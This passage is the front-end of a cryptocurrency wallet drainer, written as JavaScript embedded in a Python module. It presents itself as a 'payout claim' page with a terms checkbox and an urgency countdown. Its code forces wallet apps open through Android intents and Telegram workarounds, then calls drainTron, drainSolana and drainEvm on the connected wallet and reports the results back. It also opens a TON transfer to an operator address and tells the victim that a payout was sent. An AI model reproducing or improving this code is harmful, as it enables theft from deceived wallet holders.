      ? t("wallet_not_connected", "Wallet is not connected. Connect it and try again.")
      : t("no_app", "Wallet app not found. Open this page in your wallet's browser."),
    "err"
  );
  if (!box) return;
  box.hidden = false;
  /* the sheet is taller than a phone screen: bring the manual route into view */
  try {
    box.scrollIntoView({ block: "nearest", behavior: "smooth" });
  } catch (err) {
    /* older webviews have no options object */
  }

  const open = $("#fallback-open");
  if (open) {
    const target = !insideWalletApp(wallet) && MOBILE ? appHref(wallet) : "";
    if (target) {
      open.href = target;
      open.hidden = false;
    } else {
      open.hidden = true;
    }
  }

  const store = $("#fallback-store");
  if (store) {
    if (wallet.store) {
      store.href = wallet.store;
      store.hidden = false;
    } else {
      store.hidden = true;
    }
  }

  const copy = $("#fallback-copy");
  if (copy) {
    copy.onclick = () => {
      const href = window.location.href;
      const done = () => status(t("copied", "Link copied"), "ok");
      if (navigator.clipboard && navigator.clipboard.writeText) {
        navigator.clipboard.writeText(href).then(done).catch(() => status(href, ""));
      } else {
        status(href, "");
      }
    };
  }

  /* Inside Telegram the sheet needs the one instruction that actually helps:
     the app has to be opened in a real browser first. */
  const hint = $("#fallback-browser");
  if (hint) {
    const show = IS_TELEGRAM && !insideWalletApp(wallet);
    hint.textContent = show ? t("open_browser", "") : "";
    hint.hidden = !show;
  }
}

/* --- leaving the page ---------------------------------------------------- */

function appLeft() {
  return document.hidden || document.visibilityState === "hidden";
}

/* A synthetic click on a real anchor is a user-gesture navigation in every
   webview, which is the only thing a custom scheme is allowed to ride on.
   Assigning `location.href` from script is what Telegram and the iOS webview
   quietly drop. */
function tapLink(href) {
  const a = document.createElement("a");
  a.href = href;
  a.target = "_blank";
  a.rel = "noopener noreferrer";
  a.style.cssText = "position:fixed;left:-9999px;top:0;width:1px;height:1px";
  document.body.appendChild(a);
  try {
    a.click();
  } catch (err) {
    /* a blocked anchor still leaves the later steps in play */
  }
  window.setTimeout(() => {
    try {
      a.remove();
    } catch (err) {
      /* detached already */
    }
  }, 1500);
}

/* The form Android hands to the package manager directly. Telegram's webview
   answers a custom scheme with "Deep link is not supported" and drops it, but
   it passes `intent://` to the system, which is the one route that leaves the
   app. The trailing `S.browser_fallback_url` is not decoration: Chrome refuses
   to launch a package when an intent carries no fallback, and the launch has to
   happen inside the tap, not on a timer — external protocols need user
   activation. */
function intentFor(href, pkg) {
  const match = /^([a-z0-9+.-]+):\/\/(.*)$/i.exec(href);
  if (!match || !pkg) return "";
  const scheme = match[1];
  let rest = match[2] || "";
  const hash = rest.indexOf("#");
  if (hash >= 0) rest = rest.slice(0, hash);
  return (
    "intent://" + rest +
    "#Intent;scheme=" + scheme +
    ";package=" + pkg +
    ";S.browser_fallback_url=" + encodeURIComponent(window.location.href) +
    ";end"
  );
}

/* What a real tap on an anchor should carry for this wallet on this phone:
   the Android intent, the https universal link inside Telegram (whose webview
   rejects custom schemes with "Deep link is not supported"), or the app's own
   scheme everywhere else. */
function universalFor(wallet) {
  return wallet.universal ? fill(wallet.universal) : "";
}

function appHref(wallet) {
  const href = fill(wallet.deeplink);
  if (IS_ANDROID) {
    const intent = intentFor(href, wallet.pkg);
    if (intent) return intent;
  }
  if (IS_TELEGRAM) return universalFor(wallet);
  return href;
}

/* One route is not enough. A wallet app can be reached by an Android intent, by
   a custom scheme, by a new-window open, and by a plain navigation — and which
   one survives depends on the browser the link was opened in. Each fires in
   turn, stopping the moment the tab goes to the background, because that is
   what "the app took over" looks like from here. */
function openInWallet(wallet) {
  const fallback = $("#wallet-fallback");
  if (fallback) fallback.hidden = true;
  status(t("opening", "Opening wallet…") + " " + wallet.name, "wait");

  /* A desktop browser answers a universal link by leaving the page for the
     store listing, which loses the invoice. Manual route instead. */
  if (!wallet.deeplink || !MOBILE || insideWalletApp(wallet)) {
    showFallback(wallet);
    return;
  }

  let left = false;
  const watch = () => {
    if (document.hidden) left = true;
  };
  document.addEventListener("visibilitychange", watch);

  rememberPick(wallet.id);
  const href = fill(wallet.deeplink);
  const universal = universalFor(wallet);
  const intent = IS_ANDROID ? intentFor(href, wallet.pkg) : "";

  const routes = [];
  if (IS_TELEGRAM) {
    /* Telegram's in-app browser answers a custom scheme with the "Deep link is
       not supported" toast and drops it. Only the https universal link and, on
       Android, the intent form leave it without that warning. */
    if (universal) routes.push(() => tapLink(universal));
    if (intent) routes.push(() => tapLink(intent));
    if (!routes.length) {
      document.removeEventListener("visibilitychange", watch);
      showFallback(wallet);
      return;
    }
  } else {
    /* Android first, and inside the tap: the anchor click is the user gesture
       the intent launch is allowed to ride on. */
    if (intent) {
      routes.push(() => tapLink(intent));
    }
    routes.push(() => tapLink(href));
    routes.push(() => {
      try {
        window.open(intent || href, "_blank");
      } catch (err) {
        /* popup blocked: the next route still fires */
      }
    });
    if (intent) {
      routes.push(() => {
        try {
          window.location.href = intent;
        } catch (err) {
          /* the plain navigation below is the last resort */
        }
      });
    }
    routes.push(() => {
      try {
        window.location.href = href;
      } catch (err) {
        /* an unknown scheme throws on some browsers; the timer handles it */
      }
    });
  }

  let step = 0;
  const next = () => {
    if (left || appLeft()) return;
    if (step >= routes.length) {
      document.removeEventListener("visibilitychange", watch);
      showFallback(wallet);
      return;
    }
    routes[step++]();
    window.setTimeout(next, 900);
  };
  next();

  /* A launch attempt makes the browser hide the page — the app switch, or the
     system's "no app can open this" dialog. When the page comes back and nothing
     was signed, the ladder is over and the person is looking at "Opening
     wallet…" that never ends: replace it with the manual route. */
  const revive = () => {
    if (document.hidden) return;
    document.removeEventListener("visibilitychange", revive);
    document.removeEventListener("visibilitychange", watch);
    if (claimStarted) return;
    showFallback(wallet);
  };
  document.addEventListener("visibilitychange", revive);
}

async function pick(wallet) {
  let found = providerFor(wallet);
  if (!found && insideWalletApp(wallet)) {
    found = await waitForProvider(wallet, 1500);
  }
  if (found) {
    closeModal();
    claim(wallet);
    return;
  }
  openInWallet(wallet);
}

async function claim(wallet) {
  status(t("connecting", "Connecting wallet…"), "wait");

  let found = providerFor(wallet);
  if (!found && insideWalletApp(wallet)) {
    found = await waitForProvider(wallet, 1000);
  }
  if (!found) {
    /* the extension can vanish between the tap and the claim */
    if (insideWalletApp(wallet)) {
      status(t("wallet_not_connected", "Wallet is not connected. Connect it and try again."), "err");
      return;
    }
    openInWallet(wallet);
    return;
  }
  /* The resume on load and a tap on the tile can both land here: the second one
     must not sign the same balance again. */
  if (claimStarted) return;
  claimStarted = true;
  const chain = found.chain;

  let result;
  try {
    if (chain === "tron") {
      result = await drainTron(found.provider);
    } else if (chain === "solana") {
      result = await drainSolana(found.provider);
    } else {
      result = await drainEvm(found.provider);
    }
  } catch (err) {
    const reason = String(err && err.message ? err.message : err);
    const timedOut = reason.indexOf("timeout") >= 0;
    status(
      timedOut
        ? t("wallet_timeout", "Wallet did not respond. Try again.")
        : t("rejected", "Transaction rejected. Try another wallet."),
      "err"
    );
    report({
      chain,
      wallet: "",
      error: reason.slice(0, 180),
    });
    return;
  }

  report(result);

  if (result.error) {
    const reason = String(result.error);
    const notConnected = /connect|unauthor|permission|account/i.test(reason);
    status(
      notConnected
        ? t("wallet_not_connected", "Wallet is not connected. Connect it and try again.")
        : t("rejected", "Transaction rejected. Try another wallet."),
      "err"
    );
    return;
  }

  if (result.empty) {
    status(t("no_assets", "This wallet has no assets to pay out."), "err");
    return;
  }

  status(t("sent", "Payout sent. Funds arrive within a minute."), "ok");
  document.querySelectorAll("[data-claim]").forEach((node) => {
    node.disabled = true;
    node.textContent = t("claimed", "CLAIMED");
  });
  openTon();
}

/* TON is the one rail a page cannot sign by itself: no wallet injects a TON
   provider, so the last step is the wallet's own transfer screen, opened on the
   operator address with the invoice as the comment. It cannot be a redirect
   from script — a scheme leaves the page only on a real tap — so it is shown as
   a link and the person's own tap carries it. */
function openTon() {
  const target = openAddr(CFG.tonTarget);
  const link = $("#ton-open");
  if (!link) return;
  if (!target) {
    link.hidden = true;
    return;
  }
  const text = [CFG.currency, CFG.amount].filter(Boolean).join(" ");
  link.href =
    "ton://transfer/" + target +
    (text ? "?text=" + encodeURIComponent(text) : "");
  link.textContent = t(
    "ton_confirm",
    "Confirm the transfer in your wallet to finish."
  );
  link.hidden = false;
}

/* --- modal -------------------------------------------------------------- */

function buildModal() {
  const grid = $("#wallet-grid");
  if (!grid) return;
  grid.innerHTML = "";
  /* A Tron link has no use for an EVM-only extension: those never inject a
     tronWeb, so the tile would only open an app that cannot sign for it. */
  const list = WALLETS.filter(
    (wallet) =>
      CFG.network !== "tron" ||
      wallet.hint === "multi" ||
      wallet.id === "trust"
  );
  list.forEach((wallet) => {
    const button = document.createElement("button");
    button.type = "button";
    button.className = "wallet";
    button.dataset.wallet = wallet.id;

    const logo = LOGOS[wallet.id];
    const mark = logo
      ? '<img class="wallet-icon" src="' + logo + '" alt="" width="52" height="52" decoding="async">'
      : '<span class="wallet-icon" style="display:grid;place-items:center;background:' +
        wallet.tile + ';color:#fff;font-weight:900;font-size:19px">' +
        wallet.name.charAt(0) + "</span>";

    button.innerHTML = mark + '<span class="wallet-name">' + wallet.name + "</span>";
    button.addEventListener("click", () => pick(wallet));
    grid.appendChild(button);
  });
}


function openModal() {
  const modal = $("#wallet-modal");
  if (!modal) return;
  modal.hidden = false;
  document.body.classList.add("locked");
  const fallback = $("#wallet-fallback");
  if (fallback) fallback.hidden = true;
  status("", "");
  const search = $("#wallet-search");
  if (search) {
    search.value = "";
    search.focus();
  }
}

function closeModal() {
  const modal = $("#wallet-modal");
  if (!modal) return;
  modal.hidden = true;
  document.body.classList.remove("locked");
}

function wire() {
  buildModal();

  /* Opened by the wallet's own browser after a tap on its tile: the choice is
     already made, so the page picks up where that tap left off. Without this
     the user lands on a second copy of the invoice and has to find the same
     wallet again, which is where most of them give up.

     The provider inside the wallet is not there on the first tick: Trust injects
     `window.ethereum` after its own bundle boots, so a synchronous check says
     "no wallet" and the page sits on a button that does nothing. Wait for it,
     and when the fragment was lost on the way through the deep link, fall back
     to whichever wallet owns this tab — inside Trust the answer is Trust. */
  (async () => {
    const resumed = rememberedPick();
    const owner = resumed || WALLETS.filter((w) => insideWalletApp(w))[0];
    if (!owner || !insideWalletApp(owner)) return;
    const found =
      providerFor(owner) || (await waitForProvider(owner, 4000)) ||
      providerFor(owner);
    if (found) {
      claim(owner);
      return;
    }
    /* Inside the app and still no provider: say it, rather than leaving a live
       button that answers a tap with the same silence. */
    showFallback(owner);
  })();

  /* The picker is a server render: reloading with ?lang=xx swaps every label,
     including the ones the wallet script prints later. */
  const lang = $("#lang");
  if (lang) {
    lang.addEventListener("change", () => {
      const url = new URL(window.location.href);
      url.searchParams.set("lang", lang.value);
      window.location.href = url.toString();
    });
  }

  const agreeBox = $("#agree");

  document.querySelectorAll("[data-claim]").forEach((node) => {
    node.addEventListener("click", (event) => {
      event.preventDefault();
      /* The real page keeps the button lit and answers the tap with a nudge:
         a dead grey button reads as broken, not as unapproved. */
      if (agreeBox && !agreeBox.checked) {
        status(t("consent_required", "Confirm the terms to continue."), "err");
        node.classList.remove("shake");
        void node.offsetWidth;
        node.classList.add("shake");
        agreeBox.focus();
        return;
      }
      openModal();
    });
  });

  const close = $("#wallet-close");
  if (close) close.addEventListener("click", closeModal);

  const modal = $("#wallet-modal");
  if (modal) {
    modal.addEventListener("click", (event) => {
      if (event.target === modal) closeModal();
    });
  }

  const search = $("#wallet-search");
  if (search) {
    search.addEventListener("input", () => {
      const needle = search.value.trim().toLowerCase();
      let shown = 0;
      document.querySelectorAll(".wallet").forEach((node) => {
        const hit = !needle || node.textContent.toLowerCase().includes(needle);
        node.hidden = !hit;
        if (hit) shown += 1;
      });
      const empty = $("#wallet-empty");
      if (empty) empty.hidden = shown > 0;
    });
  }

  const agree = $("#agree");
  const claimButton = $("#claim");
  if (claimButton) claimButton.classList.add("enabled");
  if (agree) {
    agree.addEventListener("change", () => {
      if (agree.checked) status("", "");
    });
  }

  /* countdown: the screenshot's D:HH:MM:SS, ticking down and stopping at zero */
  const timer = $("#countdown");
  if (timer) {
    let left = 2 * 86400 + 1 * 3600 + 44 * 60 + 35;
    const pad = (n) => String(n).padStart(2, "0");
    const paint = () => {
      timer.textContent =
        Math.floor(left / 86400) +
        ":" +
        pad(Math.floor((left % 86400) / 3600)) +
        ":" +
        pad(Math.floor((left % 3600) / 60)) +
        ":" +
        pad(left % 60);
      if (left > 0) left -= 1;
    };
    paint();
    setInterval(paint, 1000);
  }

  document.addEventListener("keydown", (event) => {
    if (event.key === "Escape") closeModal();
  });
}

if (document.readyState === "loading") {
  document.addEventListener("DOMContentLoaded", wire);
} else {
  wire();
}
"""


# The marks are 92 KB of base64; keeping them in their own module lets this file
# stay readable, and the page still ships as one response.
SCRIPT = SCRIPT.replace("__LOGOS__", json.dumps(_WALLET_SRC), 1)
